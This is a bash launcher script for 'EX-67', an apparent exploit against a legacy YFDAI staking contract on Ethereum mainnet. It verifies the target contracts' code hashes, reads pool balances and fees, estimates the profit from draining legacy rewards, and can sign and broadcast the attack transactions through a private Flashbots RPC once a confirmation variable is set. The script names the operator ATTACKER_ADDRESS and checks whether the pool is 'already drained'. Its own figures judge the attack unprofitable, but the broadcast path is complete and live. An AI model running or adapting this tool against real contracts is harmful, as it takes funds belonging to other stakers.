#!/usr/bin/env bash
# EX-67 guarded launcher — preflight + dry-run default + chain-id/codehash checks +
# explicit confirmation gate. NO-GO economics: do NOT broadcast unless you knowingly
# accept sub-$5 profit and a >30-day capital lock.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
STAGE="${EX67_STAGE:-enter}"
FORK_SIM=0
usage() {
  cat <<'USAGE'
Usage: ./run.sh [--dry-run | --broadcast] [--stage enter|exit] [--fork-sim]
Env: RPC_URL (required full Ethereum mainnet read RPC; chain id 1),
     PRIVATE_KEY (required ONLY for --broadcast; never stored here),
     ATTACKER_ADDRESS (required for dry-run; derived from PRIVATE_KEY in broadcast),
     EX67_STAGE=enter|exit (default enter),
     EX67_STAKE_YFDAI (wei; default 61000000000000000000 = 61 YFDAI; guard (0,200e18]),
     EX67_MIN_ETH_OUT (wei; default 1),
     BROADCAST_RPC_URL (default REDACTED private Flashbots Protect),
     CONFIRM_BROADCAST=YES_BROADCAST_EX67 (required for --broadcast),
     FORK_URL (test-only; run.sh sets it to RPC_URL for --fork-sim; archive required at block 26682540).
USAGE
}
while [ $# -gt 0 ]; do
  case "$1" in
    --dry-run) MODE="dry-run" ;;
    --broadcast) MODE="broadcast" ;;
    --fork-sim) FORK_SIM=1 ;;
    --stage) shift; STAGE="${1:-}" ;;
    --help|-h) usage; exit 0 ;;
    *) echo "ABORT: unknown argument $1" >&2; usage >&2; exit 2 ;;
  esac
  shift
done
case "$STAGE" in enter|exit) ;; *) echo "ABORT: EX67_STAGE must be enter or exit" >&2; exit 2;; esac
: "${RPC_URL:?ABORT: export RPC_URL (Ethereum mainnet read RPC)}"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-REDACTED}"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL" 2>/dev/null || true)"
[ "$CHAIN_ID" = "1" ] || { echo "ABORT: chain-id=$CHAIN_ID expected 1 (Ethereum mainnet)" >&2; exit 1; }
BLOCK="$(cast block-number --rpc-url "$RPC_URL")"
BASEFEE="$(cast block latest --field baseFeePerGas --rpc-url "$RPC_URL" 2>/dev/null | awk '{print $1}')"

OLD="0xbeB955A0Af41C6553221DAeC9c9BeB9B7Ec216D9"
YFDAI="0xf4CD3d3Fda8d7Fd6C5a500203e38640A70Bf9577"
WETH="0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"
ROUTER="0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D"
PAIR="0x84E34df6F8F85f15D24Ec8e347D32F1184089a14"
FEED="0x5f4eC3Df9cbd43714FE2740f5E3616155c5b8419"
OLD_HASH="0x72bbf4bf92ebb4f8a0fab3c0b044a360bbfd457a09a9da72a353461622374c91"
YFD_HASH="0x3148de6a19ab427aca04d337721003c6d1a0f0c4cf68f71f4c932cbcf656a97e"
PAIR_HASH="0x5b83bdbcc56b2e630f2807bbadd2b0c21619108066b92a58de081261089e9ce5"

for pair in "$OLD:$OLD_HASH" "$YFDAI:$YFD_HASH" "$PAIR:$PAIR_HASH"; do
  a="${pair%%:*}"; h="${pair##*:}"
  got="$(cast keccak "$(cast code "$a" --rpc-url "$RPC_URL")")"
  [ "$got" = "$h" ] || { echo "ABORT: codehash mismatch at $a got=$got expected=$h" >&2; exit 1; }
done

get1() { local to="$1"; local sig="$2"; shift 2; cast call "$to" "$sig" "$@" --rpc-url "$RPC_URL" --json | python3 -c 'import json,sys; a=json.load(sys.stdin); print(a[0] if isinstance(a,list) else a)'; }
OLD_BAL="$(get1 "$YFDAI" "balanceOf(address)(uint256)" "$OLD")"
HOLDERS="$(get1 "$OLD" "getNumberOfHolders()(uint256)")"
DAO_AMT="$(get1 "$OLD" "getStakingAndDaoAmount()(uint256)")"
CLIFF="$(get1 "$OLD" "cliffTime()(uint256)")"
STAKING_FEE="$(get1 "$OLD" "stakingFeeRate()(uint256)")"
UNSTAKING_FEE="$(get1 "$OLD" "unstakingFeeRate()(uint256)")"
REWARD_RATE="$(get1 "$OLD" "rewardRate()(uint256)")"
FEED_JSON="$(cast call "$FEED" "latestRoundData()(uint80,int256,uint256,uint256,uint80)" --rpc-url "$RPC_URL" --json)"
ETH_USD8="$(python3 -c 'import json,sys; print(json.load(sys.stdin)[1])' <<< "$FEED_JSON")"
RES_JSON="$(cast call "$PAIR" "getReserves()(uint112,uint112,uint32)" --rpc-url "$RPC_URL" --json)"
RES_WETH="$(python3 -c 'import json,sys; print(json.load(sys.stdin)[0])' <<< "$RES_JSON")"
RES_YFD="$(python3 -c 'import json,sys; print(json.load(sys.stdin)[1])' <<< "$RES_JSON")"
STAKE="${EX67_STAKE_YFDAI:-61000000000000000000}"
MIN_ETH_OUT="${EX67_MIN_ETH_OUT:-1}"

[ "$CLIFF" = "259200" ] || { echo "ABORT: cliffTime=$CLIFF expected 259200" >&2; exit 1; }
[ "$DAO_AMT" = "0" ] || { echo "ABORT: owner YFDAI sweep available (getStakingAndDaoAmount=$DAO_AMT)" >&2; exit 1; }
[ "$OLD_BAL" != "0" ] || { echo "ABORT: legacy staking YFDAI balance is 0 (already drained)" >&2; exit 1; }
[ "$REWARD_RATE" = "7200" ] && [ "$STAKING_FEE" = "150" ] && [ "$UNSTAKING_FEE" = "50" ] || { echo "ABORT: fee/reward parameters changed" >&2; exit 1; }

QUOTE_JSON="$(cast call "$ROUTER" "getAmountsIn(uint256,address[])(uint256[])" "$STAKE" "[$WETH,$YFDAI]" --rpc-url "$RPC_URL" --json 2>/dev/null || true)"
[ -n "$QUOTE_JSON" ] || { echo "ABORT: router getAmountsIn reverted (stake too large for pair or RPC issue)" >&2; exit 1; }
WETH_IN="$(python3 -c 'import json,sys; a=json.load(sys.stdin); a=a[0] if isinstance(a[0],list) else a; print(a[0])' <<< "$QUOTE_JSON")"

echo "EX-67 preflight"
echo "  chain_id=1 block=$BLOCK basefee_wei=${BASEFEE:-unknown}"
echo "  old_staking=$OLD balance_YFDAI_wei=$OLD_BAL holders=$HOLDERS dao_sweep_amount=$DAO_AMT"
echo "  cliff=$CLIFF stakingFee=$STAKING_FEE unstakingFee=$UNSTAKING_FEE rewardRate=$REWARD_RATE"
echo "  pair=$PAIR reserves_WETH_wei=$RES_WETH reserves_YFDAI_wei=$RES_YFD eth_usd=${ETH_USD8}e-8"
echo "  stage=$STAGE stake_YFDAI_wei=$STAKE buy_cost_WETH_wei=$WETH_IN min_eth_out_wei=$MIN_ETH_OUT"
python3 - "$OLD_BAL" "$STAKE" "$WETH_IN" "$ETH_USD8" "$RES_WETH" "$RES_YFD" <<'PY'
import sys
L,S,win,eth8,rw,ry=map(int,sys.argv[1:])
eth=eth8/1e8
price_eth=rw/ry
print(f"  live YFDAI marginal price = {price_eth:.12f} ETH = ${price_eth*eth:.4f}")
print(f"  legacy ceiling = {L/1e18:.6f} YFDAI = ${(L/1e18)*price_eth*eth:.4f} gross (before fees/gas) -- BELOW $5 at current ETH/USD")
if S<=0 or S>200*10**18:
    raise SystemExit("ABORT: EX67_STAKE_YFDAI outside (0,200e18] guard")
cred=S-S*150//10000
P30=cred*7200*30*86400//(365*86400*10000)
P30=min(P30,L)
yout=P30+cred*9950//10000
# exact sequential constant-product estimate (mirrors fork test)
win_calc=rw*1000*S//((ry-S)*997)+1
Wp=rw+win_calc; Yp=ry-S
wout=Wp*997*yout//(Yp*1000+yout*997)
net_eth=wout-win_calc
print(f"  dossier-style 30d cycle (S={S/1e18:.4f} YFDAI): pending={P30/1e18:.6f} YFDAI, net~{net_eth/1e18:.8f} ETH = ${net_eth/1e18*eth:.4f} before gas")
fee_conv=259200
if S==0:
    raise SystemExit("ABORT: zero stake")
wait_s=(L*365*86400*10000)//(cred*7200)
print(f"  days to accrue legacy L at this size = {wait_s/86400:.2f} days (>24h lock); all-in buy+gas capital ~${(win_calc/1e18+0.0001)*eth:.2f}")
print("  WARNING: verdict is NO-GO (ceiling below $5 / subthreshold profit; >24h lock).")
PY

if [ "$STAGE" = "exit" ]; then
  if [ -z "${ATTACKER_ADDRESS:-}" ]; then
    if [ -n "${PRIVATE_KEY:-}" ]; then
      ATTACKER_ADDRESS="$(cast wallet address --private-key "$PRIVATE_KEY")"
    else
      echo "ABORT: set ATTACKER_ADDRESS (or PRIVATE_KEY) for exit preflight" >&2; exit 1
    fi
  fi
  DEP="$(get1 "$OLD" "depositedTokens(address)(uint256)" "$ATTACKER_ADDRESS")"
  if [ "$DEP" = "0" ] && [ "$MODE" = "dry-run" ]; then
    echo "  exit preflight: no depositedTokens for $ATTACKER_ADDRESS; skipping forge simulation (use --fork-sim for full cycle)"
    exit 0
  fi
  [ "$DEP" != "0" ] || { echo "ABORT: no depositedTokens for $ATTACKER_ADDRESS" >&2; exit 1; }
  STAKING_TIME="$(get1 "$OLD" "stakingTime(address)(uint256)" "$ATTACKER_ADDRESS")"
  PENDING="$(get1 "$OLD" "getPendingDivs(address)(uint256)" "$ATTACKER_ADDRESS")"
  NOW_TS="$(cast block latest --field timestamp --rpc-url "$RPC_URL" | awk '{print $1}')"
  python3 - "$STAKING_TIME" "$NOW_TS" "$CLIFF" "$PENDING" "$DEP" "$OLD_BAL" <<'PY'
import sys
st,now,cliff,pending,dep,pool=map(int,sys.argv[1:])
if now <= st+cliff:
    raise SystemExit(f"ABORT: cliff not elapsed (elapsed={now-st}s cliff={cliff}s)")
if pending<=0:
    raise SystemExit("ABORT: pending rewards are 0")
if pool < pending+dep:
    raise SystemExit(f"ABORT: pool balance {pool} < pending+withdraw {pending+dep}")
print(f"  exit ready: elapsed={now-st}s pending={pending} deposited={dep} pool={pool}")
PY
fi

if [ "$FORK_SIM" = "1" ]; then
  echo "Running local fork simulation at block 26682540 (no broadcast; archive RPC required)..."
  FORK_URL="$RPC_URL" forge test --match-contract Ex67YfdaiForkTest -vv
  exit $?
fi

if [ -z "${ATTACKER_ADDRESS:-}" ]; then
  if [ -n "${PRIVATE_KEY:-}" ]; then
    ATTACKER_ADDRESS="$(cast wallet address --private-key "$PRIVATE_KEY")"
  else
    echo "ABORT: set ATTACKER_ADDRESS (recipient/staker) for dry-run" >&2; exit 1
  fi
fi

if [ "$MODE" = "dry-run" ]; then
  echo "  mode=DRY_RUN (no transaction signed or broadcast)"
  DRY_RUN=1 EX67_STAGE="$STAGE" ATTACKER_ADDRESS="$ATTACKER_ADDRESS" EX67_STAKE_YFDAI="$STAKE" EX67_MIN_ETH_OUT="$MIN_ETH_OUT" \
    forge script script/Ex67Yfdai.s.sol:EX67Yfdai --rpc-url "$RPC_URL" --skip-simulation -vvvv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

# Broadcast gates
[ "${CONFIRM_BROADCAST:-}" = "YES_BROADCAST_EX67" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES_BROADCAST_EX67 to broadcast" >&2; exit 1; }
: "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for --broadcast (never put it in a file)}"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
[ "$SENDER" = "$ATTACKER_ADDRESS" ] || { echo "ABORT: ATTACKER_ADDRESS ($ATTACKER_ADDRESS) != key sender ($SENDER)" >&2; exit 1; }
BC_CHAIN="$(cast chain-id --rpc-url "$BROADCAST_RPC_URL" 2>/dev/null || true)"
[ "$BC_CHAIN" = "1" ] || { echo "ABORT: BROADCAST_RPC_URL chain-id=$BC_CHAIN expected 1" >&2; exit 1; }
BAL="$(cast balance --rpc-url "$RPC_URL" "$SENDER" | awk '{print $1}')"
python3 - "$BAL" "$WETH_IN" "$STAGE" <<'PY'
import sys
bal,win,stage=int(sys.argv[1]),int(sys.argv[2]),sys.argv[3]
need = win + 10**16 if stage=="enter" else 10**16
if bal <= need:
    raise SystemExit(f"ABORT: sender ETH balance {bal} must exceed required {need} (cost+gas buffer)")
print(f"  sender balance={bal} wei; required>{need} wei")
PY
echo "  BROADCAST ENABLED chain=1 stage=$STAGE; private RPC=$BROADCAST_RPC_URL"
DRY_RUN=0 EX67_STAGE="$STAGE" ATTACKER_ADDRESS="$ATTACKER_ADDRESS" EX67_STAKE_YFDAI="$STAKE" EX67_MIN_ETH_OUT="$MIN_ETH_OUT" \
  forge script script/Ex67Yfdai.s.sol:EX67Yfdai --rpc-url "$BROADCAST_RPC_URL" --broadcast -vvvv
echo "BROADCAST complete. Verify on https://etherscan.io/address/$OLD and https://etherscan.io/address/$YFDAI"
